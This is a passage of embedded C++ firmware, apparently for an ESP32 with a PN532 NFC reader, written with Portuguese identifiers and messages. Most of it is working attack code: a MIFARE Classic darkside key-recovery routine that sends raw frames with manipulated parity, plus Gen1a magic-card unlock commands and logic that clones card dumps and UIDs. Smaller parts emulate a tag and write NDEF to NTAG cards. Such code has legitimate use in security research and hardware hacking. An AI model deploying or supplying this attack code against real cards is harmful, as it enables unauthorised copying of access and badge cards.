  if (nfcSetor >= nfcLendo.setoresTotal) { nfcTerminaLeitura(); return; }
  nfcSub = L_AUTH;                                   // cartao segue ativo: autentica o proximo setor direto
  if (atual == NFC_ESCANEA) redesenha(NFC_PROG);
}
static void nfcSucessoClone(bool uid) {
  char d[120]; uint16_t b = nfcGuardados[nfcSel].blocos;
  Serial.printf("clone: ok uid=%d blocos=%u\n", uid ? 1 : 0, (unsigned)b);
  nfcResultaPara = NFC;
  if (uid) {
    snprintf(d, sizeof d, "Clone Gen1a: UID, chaves e dados copiados e conferidos (%u blocos).", (unsigned)b);
    nfcResultado(true, uid, "Clone Gen1a completo", d);
  } else {
    snprintf(d, sizeof d, "Clone comum: dados copiados; o UID ficou o do destino. Um cartão Gen1a copiaria o UID.");
    nfcResultado(true, uid, "Clone comum (dados)", d);
  }
}

// ---------- estados: nfcLanca enfileira o comando, nfcRecebe trata a resposta
struct NfcMagiaPasso { uint8_t cmd; uint8_t p[6]; uint8_t n; };
static const NfcMagiaPasso NFC_MAGIA[] = {
  {0x08, {0x63, 0x02, 0x00, 0x63, 0x03, 0x00}, 6},   // desliga CRC do PN532
  {0x42, {0x50, 0x00, 0x57, 0xCD}, 4},               // HALT
  {0x08, {0x63, 0x3D, 0x07}, 3},                     // BitFraming 7 bits
  {0x42, {0x40}, 1},                                 // unlock 1 (espera 0A)
  {0x08, {0x63, 0x3D, 0x00}, 3},                     // BitFraming normal
  {0x42, {0x43}, 1},                                 // unlock 2 (espera 0A)
  {0x08, {0x63, 0x02, 0x80, 0x63, 0x03, 0x80}, 6},   // religa CRC do PN532
};
static const int NFC_MAGIA_PASSOS = (int)(sizeof(NFC_MAGIA) / sizeof(NFC_MAGIA[0]));
static const uint8_t NFC_SAM[] = {0x01, 0x14, 0x01}, NFC_TENTA[] = {0x05, 0xFF, 0x01, 0x05}, NFC_POLLA[] = {0x01, 0x00}, NFC_POLLB[] = {0x01, 0x03, 0x00};
static int nfcCandTotal() { return nfcCandidatos.total(); }
static const uint8_t *nfcChaveCand(int cand, bool &tipoB) { return nfcCandidatos.chave(cand, tipoB); }
static void nfcLembraChave(int pos) { nfcCandidatos.lembra(pos); }
static const uint8_t *nfcChaveLeitura(int cand, bool &tipoB) {
  if (dark.testando) { tipoB = dark.tipoB; return darkCandidatas[darkCandidata]; }
  return nfcChaveCand(cand, tipoB);
}
static void nfcMandaAuth(uint8_t bloco, bool tipoB, const uint8_t *k, const nfcp::Cartao &c) {
  uint8_t p[19] = {0x01, (uint8_t)(tipoB ? 0x61 : 0x60), bloco};
  memcpy(p + 3, k, 6); memcpy(p + 9, c.uid, c.uidN);
  nfcPede(0x40, p, 9 + c.uidN);
}
static void nfcMandaLe(uint8_t bloco) { uint8_t p[3] = {0x01, 0x30, bloco}; nfcPede(0x40, p, 3); }
static void nfcMandaGrava(uint8_t bloco, const uint8_t *d) { uint8_t p[19] = {0x01, 0xA0, bloco}; memcpy(p + 3, d, 16); nfcPede(0x40, p, 19); }
static void nfcGravaDoDump(uint16_t bloco, const NfcGuardado &g) {
  const uint8_t *d = g.dump + (size_t)bloco * 16; uint8_t trailer[16];
  if (nfcp::trailer(bloco)) {
    int setor = bloco < 128 ? bloco / 4 : 32 + (bloco - 128) / 16;
    bool b = (g.tipoB >> setor) & 1; nfcp::preparaTrailer(d, trailer, b, g.chave[setor]); d = trailer;
  }
  nfcMandaGrava(bloco, d);
}

static const uint8_t DARK_CRC_OFF[] = {0x63, 0x02, 0x00, 0x63, 0x03, 0x00};
static const uint8_t DARK_CRC_ON[] = {0x63, 0x02, 0x80, 0x63, 0x03, 0x80};
static const uint8_t DARK_TX_NORMAL[] = {0x63, 0x3D, 0x00}, DARK_RX_CONTROL[] = {0x63, 0x3C};
static void darkCampo(uint32_t m) { nfcSumiu = m; nfcDepoisCampo = D_POLL; nfcSub = CAMPO_OFF; }
static void darkReiniciaNr(bool novoNonce = false) {
  if (novoNonce) dark.nr = 0xDEADBEEF; else dark.nr++;
  dark.fase = -1; dark.parBase = dark.tentativa = 0;
  memset(dark.ks, 0, sizeof dark.ks); memset(dark.par, 0, sizeof dark.par);
}
static void darkInicia() {
  if (nfcLendo.c.uidN != 4 && nfcLendo.c.uidN != 7) { nfcAbortaLeitura("o cartão informou um UID inválido para MIFARE Classic."); return; }
  dark = {}; dark.ativo = true; dark.uid = nfcd::be32(nfcLendo.c.uid + nfcLendo.c.uidN - 4);
  dark.inicio = millis(); darkCampo(millis());
  Serial.printf("nfc: darkside setor %u key A\n", (unsigned)(nfcSetor + 1));
}
static void darkPreparaFalha(const char *msg, bool final) {
  snprintf(dark.erro, sizeof dark.erro, "%s", msg); dark.falhaFinal = final; nfcSub = D_RESTORE;
}
static void darkFalhaAgora(uint32_t m) {
  if (!dark.falhaFinal && !dark.tipoB) {
    dark.testando = false; dark.tipoB = true; dark.nr = 0xDEADBEEF; dark.inicio = m; dark.sondas = dark.mudancasNt = 0;
    dark.fase = -1; dark.parBase = dark.tentativa = 0; dark.erro[0] = 0;
    Serial.printf("nfc: darkside setor %u key B\n", (unsigned)(nfcSetor + 1)); darkCampo(m); return;
  }
  char d[120]; snprintf(d, sizeof d, "setor %u: %s", (unsigned)(nfcSetor + 1), dark.erro);
  nfcAbortaLeitura(d);
}
static void darkMudaParidade() {
  if (dark.fase < 0) { if (dark.parBase == 0xFF) darkReiniciaNr(); else dark.parBase++; }
  else if (dark.tentativa >= 31) darkReiniciaNr(); else dark.tentativa++;
}
static void darkProcessaBits(int bits) {
  if (bits != 4) { darkMudaParidade(); return; }
  if (dark.fase < 0) { dark.fase = 0; dark.tentativa = 0; return; }
  dark.ks[dark.fase] = dark.nack ^ 0x5; dark.par[dark.fase] = dark.parAtual;
  dark.fase++; dark.tentativa = 0;
}
static void darkTarefa(void *) {
  uint64_t parInfo = 0, ksInfo = 0;
  for (int c = 0; c < 8; c++) {
    ksInfo |= (uint64_t)(dark.ks[c] & 0x0F) << ((7 - c) * 8);
    for (int i = 0; i < 8; i++) parInfo |= (uint64_t)((dark.par[c] >> (7 - i)) & 1) << ((7 - c) * 8 + i);
  }
  int n = darkside_recover_keys_cancel(dark.uid, dark.nt, parInfo, ksInfo, dark.nr, dark.ar,
                                       &darkCandidatas[0][0], DARK_MAX_CAND, &darkCancela);
  __sync_synchronize(); darkResultado = n; darkCalculando = false;
  vTaskDelete(nullptr);
}
static void darkIniciaCalculo() {
  if (darkCalculando) { darkPreparaFalha("o cálculo anterior ainda não terminou.", true); return; }
  darkCancela = 0; darkResultado = 0; darkCalculando = true; nfcSub = D_COMPUTE; nfcOcioso = true;
  if (xTaskCreatePinnedToCore(darkTarefa, "darkside", 4096, nullptr, 1, nullptr, 0) != pdPASS) {
    darkCalculando = false; darkResultado = -4;
  }
}
static void darkPreparaCandidata(uint32_t m) {
  nfcCand = 0; dark.testando = true; nfcDepoisCampo = L_POLL; nfcSub = CAMPO_OFF; nfcSumiu = m;
}
static void darkRecebeCalculo(uint32_t m) {
  if (darkCalculando) return;
  if (!dark.ativo || nfcModo != NM_LENDO) return;
  int n = darkResultado; if (n == -2) n = DARK_MAX_CAND; darkResultado = n;
  if (n <= 0) {
    if (n == -3) return;
    dark.testando = false; darkReiniciaNr(); darkCampo(m); return;
  }
  darkCandidata = 0; darkPreparaCandidata(m);
}
static void darkCandidataFalhou(uint32_t m) {
  if (++darkCandidata < darkResultado) { darkPreparaCandidata(m); return; }
  dark.testando = false; darkReiniciaNr(); darkCampo(m);
}

static void nfcLanca() {
  switch (nfcSub) {
    case S_RESTORE: nfcPede(0x08, DARK_CRC_ON, sizeof DARK_CRC_ON); nfcSub = S_RESTORE_R; break;
    case S_SAM: nfcPede(0x14, NFC_SAM, 3); nfcSub = S_SAM_R; break;
    case S_TENTA: nfcPede(0x32, NFC_TENTA, 4); nfcSub = S_TENTA_R; break;
    case S_POLLA: nfcPede(0x4A, NFC_POLLA, 2); nfcSub = S_POLLA_R; break;
    case S_POLLB: nfcPede(0x4A, NFC_POLLB, 3); nfcSub = S_POLLB_R; break;
    case L_POLL: nfcPede(0x4A, NFC_POLLA, 2); nfcSub = L_POLL_R; break;
    case C_POLL: nfcPede(0x4A, NFC_POLLA, 2); nfcSub = C_POLL_R; break;
    case CAMPO_OFF: { static const uint8_t P[] = {0x01, 0x00}; nfcPede(0x32, P, 2); nfcSub = CAMPO_OFF_R; break; }
    case CAMPO_ON: { static const uint8_t P[] = {0x01, 0x01}; nfcPede(0x32, P, 2); nfcSub = CAMPO_ON_R; break; }
    case D_POLL: nfcPede(0x4A, NFC_POLLA, 2); nfcSub = D_POLL_R; break;
    case D_CRC_OFF: nfcPede(0x08, DARK_CRC_OFF, sizeof DARK_CRC_OFF); nfcSub = D_CRC_OFF_R; break;
    case D_AUTH: { uint8_t p[4] = {(uint8_t)(dark.tipoB ? 0x61 : 0x60), nfcp::blocoInicial(nfcSetor), 0, 0}; nfcd::crcA(p); nfcPede(0x42, p, 4); nfcSub = D_AUTH_R; break; }
    case D_TXBITS: nfcPede(0x08, DARK_TX_NORMAL, sizeof DARK_TX_NORMAL); nfcSub = D_TXBITS_R; break;
    case D_SEND: {
      uint32_t nr = dark.fase < 0 ? dark.nr : ((dark.nr & 0xFFFFFF1F) | (uint32_t)dark.fase << 5);
      dark.parAtual = nfcd::parSonda(dark.parBase, dark.fase, dark.tentativa);
      uint8_t d[8], par[8], raw[9]; nfcd::poeBe32(d, nr); nfcd::poeBe32(d + 4, dark.ar);
      for (int i = 0; i < 8; i++) par[i] = (dark.parAtual >> (7 - i)) & 1;
      if (!nfcd::empacotaPar(d, par, 8, raw, sizeof raw)) { darkPreparaFalha("quadro raw inválido.", true); break; }
      nfcPede(0x42, raw, sizeof raw); nfcSub = D_SEND_R; break;
    }
    case D_RXBITS: nfcPede(0x06, DARK_RX_CONTROL, sizeof DARK_RX_CONTROL); nfcSub = D_RXBITS_R; break;
    case D_RESTORE: nfcPede(0x08, DARK_CRC_ON, sizeof DARK_CRC_ON); nfcSub = D_RESTORE_R; break;
    case C_RESTORE: nfcPede(0x08, DARK_CRC_ON, sizeof DARK_CRC_ON); nfcSub = C_RESTORE_R; break;
    case L_AUTH: { bool b; const uint8_t *k = nfcChaveLeitura(nfcCand, b); nfcMandaAuth(nfcp::blocoInicial(nfcSetor), b, k, nfcLendo.c); nfcSub = L_AUTH_R; break; }
    case L_READ: nfcMandaLe(nfcBloco); nfcSub = L_READ_R; break;
    case U_READ: nfcMandaLe(nfcBloco); nfcSub = U_READ_R; break;
    case C_MAGIA: { const NfcMagiaPasso &p = NFC_MAGIA[nfcMagiaIdx]; nfcPede(p.cmd, p.p, p.n); nfcSub = C_MAGIA_R; break; }
    case C_MWRITE:
      if (nfcModo == NM_UID) nfcMandaGrava(0, nfcUidBloco);
      else { const NfcGuardado &g = nfcGuardados[nfcSel]; nfcGravaDoDump(nfcBlocoW, g); }
      nfcSub = C_MWRITE_R; break;
    case C_MVERIF: nfcMandaLe(nfcBlocoW); nfcSub = C_MVERIF_R; break;
    case C_AUTH: { bool b; const uint8_t *k = nfcChaveCand(nfcCand, b); nfcMandaAuth(nfcp::blocoInicial(nfcSetor), b, k, nfcDestino); nfcSub = C_AUTH_R; break; }
    case C_WRITE: { const NfcGuardado &g = nfcGuardados[nfcSel]; nfcGravaDoDump(nfcBlocoW, g); nfcSub = C_WRITE_R; break; }
    case C_VAUTH: { const NfcGuardado &g = nfcGuardados[nfcSel]; bool b = (g.tipoB >> nfcSetor) & 1; nfcMandaAuth(nfcp::blocoInicial(nfcSetor), b, g.chave[nfcSetor], nfcDestino); nfcSub = C_VAUTH_R; break; }
    case C_VREAD: nfcMandaLe(nfcBlocoW); nfcSub = C_VREAD_R; break;
    case EM_CFG: { static const uint8_t P[] = {0x30}; nfcPede(0x12, P, 1); nfcSub = EM_CFG_R; break; }   // AUTO_RATS + 14443-4 PICC
    case EM_INIT: { uint8_t p[40]; int n = nfca::montaTgInit(p, sizeof p, nfcEmUid); if (!n) break; nfcPede(0x8C, p, (uint8_t)n); nfcSub = EM_INIT_R; break; }
    case EM_GET: nfcPede(0x86, nullptr, 0); nfcSub = EM_GET_R; break;
    case EM_SET: nfcPede(0x8E, nfcEmResp, (uint8_t)nfcEmRespN); nfcSub = EM_SET_R; break;
    case G_POLL: nfcPede(0x4A, NFC_POLLA, 2); nfcSub = G_POLL_R; break;
    case G_CC: { uint8_t p[3] = {0x01, 0x30, 0x00}; nfcPede(0x40, p, 3); nfcSub = G_CC_R; break; }
    case G_WRITE: {
      uint8_t p[7] = {0x01, 0xA2, (uint8_t)(4 + nfcNtagPag), 0, 0, 0, 0};
      for (int i = 0; i < 4; i++) { uint16_t idx = (uint16_t)(nfcNtagPag * 4 + i); if (idx < nfcNtagLen) p[3 + i] = nfcNtagTlv[idx]; }
      nfcPede(0x40, p, 7); nfcSub = G_WRITE_R; break;
    }
    case G_VERIFY: {
      uint8_t p[3] = {0x01, 0x30, (uint8_t)(4 + nfcNtagPag)}; nfcPede(0x40, p, 3); nfcSub = G_VERIFY_R; break;
    }
    default: break;
  }
}
static void nfcFalhaIniciaEmulacao(uint32_t m, NfcSub tentativa) {
  if (++nfcFalhas < 3) { nfcSub = tentativa; nfcT = m + 20; return; }
  nfcEmFalha = true; nfcModo = NM_PARADO; paraNfc();
}
static void nfcRecebe(uint32_t m) {
  if (nfcStatus == -1) {
    bool alvo = nfcCmd == 0x8C || nfcCmd == 0x86 || nfcCmd == 0x8E;
    if (!alvo && ++nfcFalhas >= 6) { nfcOk = false; nfcResultado(false, false, "Leitor NFC", "o módulo parou de responder."); return; }
  } else nfcFalhas = 0;
  switch (nfcSub) {
    case S_RESTORE_R:
      if (nfcStatus != 0) { nfcResultado(false, false, "Leitor NFC", "não restaurou o modo normal do leitor."); return; }
      nfcRaw = false; nfcSub = S_SAM; break;
    case S_SAM_R: if (nfcStatus != 0) { nfcSub = S_SAM; nfcT = m + 100; return; } nfcSub = S_TENTA; break;
    case S_TENTA_R: if (nfcStatus != 0) { nfcSub = S_SAM; nfcT = m + 100; return; } nfcSub = S_POLLA; break;
    case S_POLLA_R: { nfcp::Cartao c; if (nfcp::cartao(nfcR, nfcRN, false, c)) { nfcAchou(c, m); return; } nfcSub = S_POLLB; break; }
    case S_POLLB_R: { nfcp::Cartao c; if (nfcp::cartao(nfcR, nfcRN, true, c)) { nfcAchou(c, m); return; } nfcSub = S_POLLA; nfcT = m + 10; break; }
    case L_AUTH_R: {
      if (nfcStatus == 0) {
        bool b; const uint8_t *k = nfcChaveLeitura(nfcCand, b);
        if (dark.testando) {
          Serial.printf("nfc: darkside setor %u key %c confirmada\n", (unsigned)(nfcSetor + 1), b ? 'B' : 'A');
          int idx = nfcCandidatos.adiciona(k, b);
          if (idx >= 0) { nfcCand = nfcCandidatos.posicao(idx); nfcLembraChave(nfcCand); }
        } else nfcLembraChave(nfcCand);
        dark.ativo = dark.testando = false;
        Serial.printf("nfc: setor %u aberto com pos %u (key %s)\n", (unsigned)(nfcSetor + 1), (unsigned)nfcCand, b ? "B" : "A");
        memcpy(nfcLendo.chave[nfcSetor], k, 6); if (b) nfcLendo.tipoB |= 1ull << nfcSetor; else nfcLendo.tipoB &= ~(1ull << nfcSetor);
        nfcBloco = nfcp::blocoInicial(nfcSetor); nfcLeTent = 0; nfcSub = L_READ; break;
      }
      if (nfcCand < 3) Serial.printf("nfc: auth setor %u pos %u status %d rn %u\n", (unsigned)(nfcSetor + 1), (unsigned)nfcCand, nfcStatus, (unsigned)nfcRN);
      if (dark.testando) { darkCandidataFalhou(m); break; }
      if (++nfcCand >= nfcCandTotal()) { darkInicia(); break; }
      nfcSumiu = m; nfcDepoisCampo = L_POLL; nfcSub = CAMPO_OFF; break;
    }
    case L_READ_R: {
      if (nfcStatus != 0 || nfcRN != 16) {
        Serial.printf("nfc: leitura bloco %u status %d rn %u\n", (unsigned)nfcBloco, nfcStatus, (unsigned)nfcRN);
        if (++nfcLeTent <= 2) { nfcSub = L_READ; break; }
        char d[120]; snprintf(d, sizeof d, "não deu para ler o bloco %u do setor %u.", (unsigned)nfcBloco, (unsigned)(nfcSetor + 1));
        nfcAbortaLeitura(d); break;
      }
      nfcLeTent = 0;
      uint8_t *dst = nfcLendoDump + (size_t)nfcBloco * 16; memcpy(dst, nfcR, 16);
      int ini = nfcp::blocoInicial(nfcSetor), fim = ini + nfcp::blocosDoSetor(nfcSetor);
      if (nfcBloco == fim - 1) {                        // trailer: completa com a chave usada o campo que volta zerado
        bool b = (nfcLendo.tipoB >> nfcSetor) & 1;
        if (b) memcpy(dst + 10, nfcLendo.chave[nfcSetor], 6); else memcpy(dst, nfcLendo.chave[nfcSetor], 6);
      }
      if (++nfcBloco < fim) { nfcSub = L_READ; break; }
      nfcAvancaSetor(m); break;
    }
    case U_READ_R: {
      if (nfcStatus == 0 && nfcRN == 16) {
        memcpy(nfcLendoDump + (size_t)nfcBloco * 4, nfcR, 16); nfcBloco += 4; nfcLeTent = 0;
        nfcLendo.paginas = nfcBloco; nfcLendo.blocos = nfcBloco / 4;
        if (nfcBloco >= 256) { nfcLendo.setoresOk = 1; nfcTerminaLeitura(); }
        else nfcSub = U_READ;
        break;
      }
      if (++nfcLeTent <= 2) { nfcSub = U_READ; break; }
      if (nfcBloco) { nfcLendo.setoresOk = 1; nfcTerminaLeitura(); break; }
      nfcp::Cartao c = nfcLendo.c; free(nfcLendoDump); nfcLendoDump = nullptr; nfcGuardaSoInfo(c); break;
    }
    case L_POLL_R: {
      nfcp::Cartao c;
      if (!nfcp::cartao(nfcR, nfcRN, false, c)) {
        if (m - nfcSumiu > 1500) { Serial.println("nfc: cartao retirado antes de terminar"); nfcGuardaParcial(); return; }
        nfcSub = L_POLL; nfcT = m + 30; break;
      }
      if (!nfcp::igual(c, nfcLendo.c)) { Serial.println("nfc: cartao trocado durante a leitura"); nfcGuardaParcial(); return; }
      nfcSub = L_AUTH; break;
    }
    case C_MAGIA_R: {
      bool ok = nfcStatus == 0;
      if (nfcMagiaIdx == 1) ok = true;                                // HALT nao responde
      if (!ok) nfcMagiaFalhou = true;
      if (nfcMagiaIdx == 3 || nfcMagiaIdx == 5) Serial.printf("clone: magia %u status %d dado %02X\n", (unsigned)nfcMagiaIdx, nfcStatus, nfcRN ? nfcR[0] : 0);
      if (++nfcMagiaIdx < NFC_MAGIA_PASSOS) { nfcSub = C_MAGIA; break; }
      if (nfcMagiaFalhou) {
        if (nfcModo == NM_UID) {
          nfcResultaPara = NFC_UID;
          nfcResultado(false, false, "UID não gravado", "o cartão não aceitou o desbloqueio Gen1a (não é Gen1a).");
          return;
        }
        Serial.println("clone: destino nao e' magico; gravando como cartao comum");
        nfcMagico = false; nfcSetor = 0; nfcCand = 0; nfcBlocoW = 0; nfcProgresso = 0; nfcSumiu = m;
        nfcDepoisCampo = C_POLL; nfcSub = CAMPO_OFF;
      } else {
        Serial.println(nfcModo == NM_UID ? "uid: Gen1a desbloqueado" : "clone: destino magico Gen1a desbloqueado");
        nfcMagico = true; nfcBlocoW = 0; nfcProgresso = 0; nfcSub = C_MWRITE;
      }
      if (atual == NFC_ALVO || atual == NFC_UID) redesenha(TUDO);
      break;
    }
    case C_MWRITE_R: {
      if (nfcModo == NM_UID) {
        if (nfcStatus != 0) {
          nfcResultaPara = NFC_UID;
          nfcResultado(false, false, "UID não gravado", "falha ao gravar o bloco 0 no cartão Gen1a.");
          return;
        }
        nfcProgresso = 1; nfcBlocoW = 0; nfcVerificando = true; nfcSub = C_MVERIF;
        if (atual == NFC_UID) redesenha(TUDO);
        break;
      }
      if (nfcStatus != 0) { nfcFalhaClone("falha ao gravar o bloco %u.", (unsigned)nfcBlocoW); return; }
      nfcProgresso++; nfcBlocoW++;
      if (nfcBlocoW < nfcGuardados[nfcSel].blocos) { nfcSub = C_MWRITE; break; }
      nfcBlocoW = 0; nfcVerificando = true; nfcSub = C_MVERIF;
      if (atual == NFC_ALVO) redesenha(TUDO);
      break;
    }
    case C_MVERIF_R: {
      if (nfcModo == NM_UID) {
        if (nfcStatus != 0 || nfcRN != 16) {
          nfcResultaPara = NFC_UID;
          nfcResultado(false, false, "UID não conferiu", "sem resposta ao ler o bloco 0 depois de gravar.");
          return;
        }
        if (!nfca::confereBloco0(nfcR, nfcUidBloco)) {
          nfcResultaPara = NFC_UID;
          nfcResultado(false, false, "UID não conferiu", "o bloco 0 lido não é igual ao UID enviado.");
          return;
        }
        char antigo[30], novo[30]; nfcp::hex(nfcUidOrigem, antigo);
        nfcp::Cartao c = nfcUidOrigem; memcpy(c.uid, nfcUidNovo, 4); nfcp::hex(c, novo);
        char d[140]; snprintf(d, sizeof d, "UID %s gravado e conferido no bloco 0 (antes %s).", novo, antigo);
        nfcResultaPara = NFC_UID;
        nfcResultado(true, true, "UID gravado", d);
        break;
      }
      int b = nfcBlocoW; const NfcGuardado &g = nfcGuardados[nfcSel];
      if (nfcStatus != 0 || nfcRN != 16) { nfcFalhaClone("sem resposta ao conferir o bloco %d.", b); return; }
      if (!nfcp::mesmoBloco(b, nfcR, g.dump + (size_t)b * 16, true)) { nfcFalhaClone("o bloco %d não confere depois de gravar.", b); return; }
      if (++nfcBlocoW < g.blocos) { nfcSub = C_MVERIF; break; }
      nfcSucessoClone(true); break;
    }
    case C_AUTH_R: {
      if (nfcStatus == 0) { nfcLembraChave(nfcCand); nfcBlocoW = nfcp::blocoInicial(nfcSetor); if (nfcSetor == 0) nfcBlocoW = 1; nfcSub = C_WRITE; break; }
      if (++nfcCand >= nfcCandTotal()) { nfcFalhaClone("setor %u: chave do cartão destino desconhecida.", (unsigned)(nfcSetor + 1)); return; }
      nfcSumiu = m; nfcDepoisCampo = C_POLL; nfcSub = CAMPO_OFF; break;
    }
    case CAMPO_OFF_R: nfcSub = CAMPO_ON; nfcT = m + (dark.ativo ? 10 : 30); break;
    case CAMPO_ON_R: nfcSumiu = m; nfcSub = nfcDepoisCampo; if (dark.ativo && nfcDepoisCampo == D_POLL) nfcT = m + 50; break;
    case D_POLL_R: {
      nfcp::Cartao c;
      if (!nfcp::cartao(nfcR, nfcRN, false, c)) {
        if (m - nfcSumiu > 1500) { snprintf(dark.erro, sizeof dark.erro, "cartão retirado durante a recuperação."); dark.falhaFinal = true; darkFalhaAgora(m); return; }
        nfcSub = D_POLL; nfcT = m + 30; break;
      }
      if (!nfcp::igual(c, nfcLendo.c)) { snprintf(dark.erro, sizeof dark.erro, "cartão trocado durante a recuperação."); dark.falhaFinal = true; darkFalhaAgora(m); return; }
      if (dark.sondas >= DARK_MAX_SONDAS || m - dark.inicio > DARK_MAX_MS || dark.mudancasNt > DARK_MAX_NT) {
        snprintf(dark.erro, sizeof dark.erro, "não conseguiu recuperar a chave dentro dos limites."); dark.falhaFinal = false; darkFalhaAgora(m); return;
      }
      dark.sondas++; nfcSub = D_CRC_OFF; break;
    }
    case D_CRC_OFF_R: if (nfcStatus != 0) darkPreparaFalha("não configurou o modo raw do leitor.", true); else { nfcRaw = true; nfcSub = D_AUTH; } break;
    case D_AUTH_R: {
      if (nfcStatus == 0 && nfcRN == 4) {
        uint32_t nt = nfcd::be32(nfcR);
        if (dark.nt != nt) {
          if (dark.nt) dark.mudancasNt++;
          dark.nt = nt; darkReiniciaNr(true);
        }
        nfcSub = D_TXBITS;
      } else { darkMudaParidade(); nfcSub = D_RESTORE; }
      break;
    }
    case D_TXBITS_R: if (nfcStatus != 0) darkPreparaFalha("não configurou os bits de transmissão.", true); else nfcSub = D_SEND; break;
    case D_SEND_R: dark.rxBytes = nfcStatus == 0 ? nfcRN : 0; dark.nack = nfcRN ? nfcR[0] & 0x0F : 0; nfcSub = D_RXBITS; break;
    case D_RXBITS_R: {
      int bits = nfcStatus == 0 && nfcRN ? nfcd::bitsRecebidos(dark.rxBytes, nfcR[0] & 7) : -1;
      darkProcessaBits(bits); nfcSub = D_RESTORE; break;
    }
    case D_RESTORE_R:
      if (nfcStatus != 0) { snprintf(dark.erro, sizeof dark.erro, "não restaurou o modo normal do leitor."); dark.falhaFinal = true; darkFalhaAgora(m); }
      else {
        nfcRaw = false;
        if (!dark.ativo) nfcSub = L_AUTH;
        else if (dark.erro[0]) darkFalhaAgora(m);
        else if (dark.fase == 8) darkIniciaCalculo();
        else darkCampo(m);
      }
      break;
    case C_RESTORE_R:
      if (nfcStatus != 0) { nfcFalhaClone("não restaurou o modo normal do leitor."); return; }
      nfcRaw = false; nfcSub = C_AUTH; break;
    case C_WRITE_R: {
      if (nfcStatus != 0) { nfcFalhaClone("falha ao gravar o bloco %u.", (unsigned)nfcBlocoW); return; }
      nfcProgresso++;
      int fim = nfcp::blocoInicial(nfcSetor) + nfcp::blocosDoSetor(nfcSetor);
      if (++nfcBlocoW < fim) { nfcSub = C_WRITE; break; }
      nfcSetor++; nfcCand = 0;
      if (nfcSetor < nfcGuardados[nfcSel].setoresTotal) { nfcPriorizaChaveDestino(); nfcSub = C_AUTH; break; }
      nfcSetor = 0; nfcBlocoW = 0; nfcVerificando = true; nfcSub = C_VAUTH;
      if (atual == NFC_ALVO) redesenha(TUDO);
      break;
    }
    case C_VAUTH_R: {
      if (nfcStatus != 0) { nfcFalhaClone("setor %u não autenticou ao conferir.", (unsigned)(nfcSetor + 1)); return; }
      nfcBlocoW = nfcp::blocoInicial(nfcSetor); if (nfcSetor == 0) nfcBlocoW = 1;
      nfcSub = C_VREAD; break;
    }
    case C_VREAD_R: {
      int b = nfcBlocoW; const NfcGuardado &g = nfcGuardados[nfcSel];
      if (nfcStatus != 0 || nfcRN != 16) { nfcFalhaClone("sem resposta ao conferir o bloco %d.", b); return; }
      if (!nfcp::mesmoBloco(b, nfcR, g.dump + (size_t)b * 16, false)) { nfcFalhaClone("o bloco %d não confere depois de gravar.", b); return; }
      int fim = nfcp::blocoInicial(nfcSetor) + nfcp::blocosDoSetor(nfcSetor);
      if (++nfcBlocoW < fim) { nfcSub = C_VREAD; break; }
      nfcSetor++;
      if (nfcSetor < g.setoresTotal) { nfcSub = C_VAUTH; break; }
      nfcSucessoClone(false); break;
    }
    case C_POLL_R: {
      nfcp::Cartao c;
      if (!nfcp::cartao(nfcR, nfcRN, false, c)) {
        if (m - nfcSumiu > 2000) { nfcFalhaClone("cartão destino retirado do leitor."); return; }
        nfcSub = C_POLL; nfcT = m + 30; break;
      }
      if (!nfcp::igual(c, nfcDestino)) { nfcFalhaClone("o cartão destino foi trocado."); return; }
      nfcSub = C_AUTH; break;
    }
    case EM_CFG_R:
      if (nfcStatus != 0) nfcFalhaIniciaEmulacao(m, EM_CFG); else nfcSub = EM_INIT;
      if (atual == NFC_EMULA) redesenha(CORPO);
      break;
    case EM_INIT_R:
      if (nfcStatus >= 0 && nfcRN >= 1 && nfca::modoAlvoOk(nfcR[0])) { nfcFalhas = 0; nfcSub = EM_GET; }
      else nfcFalhaIniciaEmulacao(m, EM_INIT);
      if (atual == NFC_EMULA) redesenha(CORPO);
      break;
    case EM_GET_R:
      if (nfcStatus == 0 && nfcRN > 0) {
        nfcEmRespN = nfca::respondeApdu(nfcR, nfcRN, nfcEmArquivo, nfcEmResp, sizeof nfcEmResp, nfcEmNdef, nfcEmNdefLen);
        if (nfcEmRespN > 0) { nfcEmApdus++; nfcSub = EM_SET; }
        else { nfcSub = EM_GET; }
      } else { nfcSub = EM_INIT; nfcT = m + 20; }
      break;
    case EM_SET_R:
      if (nfcStatus == 0) nfcSub = EM_GET; else { nfcSub = EM_INIT; nfcT = m + 20; }
      if (atual == NFC_EMULA) redesenha(CORPO);
      break;
    case G_POLL_R: {
      nfcp::Cartao c;
      if (!nfcp::cartao(nfcR, nfcRN, false, c)) { nfcSub = G_POLL; nfcT = m + 30; break; }
      if (c.b || c.sak != 0) {
        nfcResultaPara = NFC_CRIAR;
        nfcResultado(false, false, "NTAG não gravado", "o cartão encostado não é NTAG/Ultralight.");
        return;
      }
      nfcNtagCard = c; nfcSub = G_CC;
      break;
    }
    case G_CC_R:
      if (nfcStatus != 0 || nfcRN != 16) { nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não gravado", "não consegui ler a capacidade do cartão."); return; }
      if (!ntagw::ccValido(nfcR)) { nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não gravado", "cartão sem formato NDEF (CC inválido)."); return; }
      if (nfcNtagLen > ntagw::capacidadeBytes(nfcR)) { nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não gravado", "o conteúdo não cabe na capacidade deste cartão."); return; }
      nfcNtagPag = 0; nfcSub = G_WRITE;
      if (atual == NFC_GRAVA) redesenha(CORPO);
      break;
    case G_WRITE_R:
      if (nfcStatus != 0) { char d[80]; snprintf(d, sizeof d, "falha ao gravar a página %u.", (unsigned)(4 + nfcNtagPag)); nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não gravado", d); return; }
      nfcNtagPag++;
      if (nfcNtagPag < nfcNtagPaginas) { nfcSub = G_WRITE; if (atual == NFC_GRAVA) redesenha(CORPO); }
      else { nfcNtagPag = 0; nfcSub = G_VERIFY; if (atual == NFC_GRAVA) redesenha(CORPO); }
      break;
    case G_VERIFY_R: {
      if (nfcStatus != 0 || nfcRN != 16) { nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não gravado", "sem resposta ao conferir a gravação."); return; }
      uint16_t off = (uint16_t)(nfcNtagPag * 4); int q = min(16, (int)(nfcNtagPaginas * 4 - off));
      for (int i = 0; i < q; i++) {
        uint8_t esperado = (off + i < nfcNtagLen) ? nfcNtagTlv[off + i] : 0;
        if (nfcR[i] != esperado) { nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não confere", "os dados lidos diferem do que foi gravado."); return; }
      }
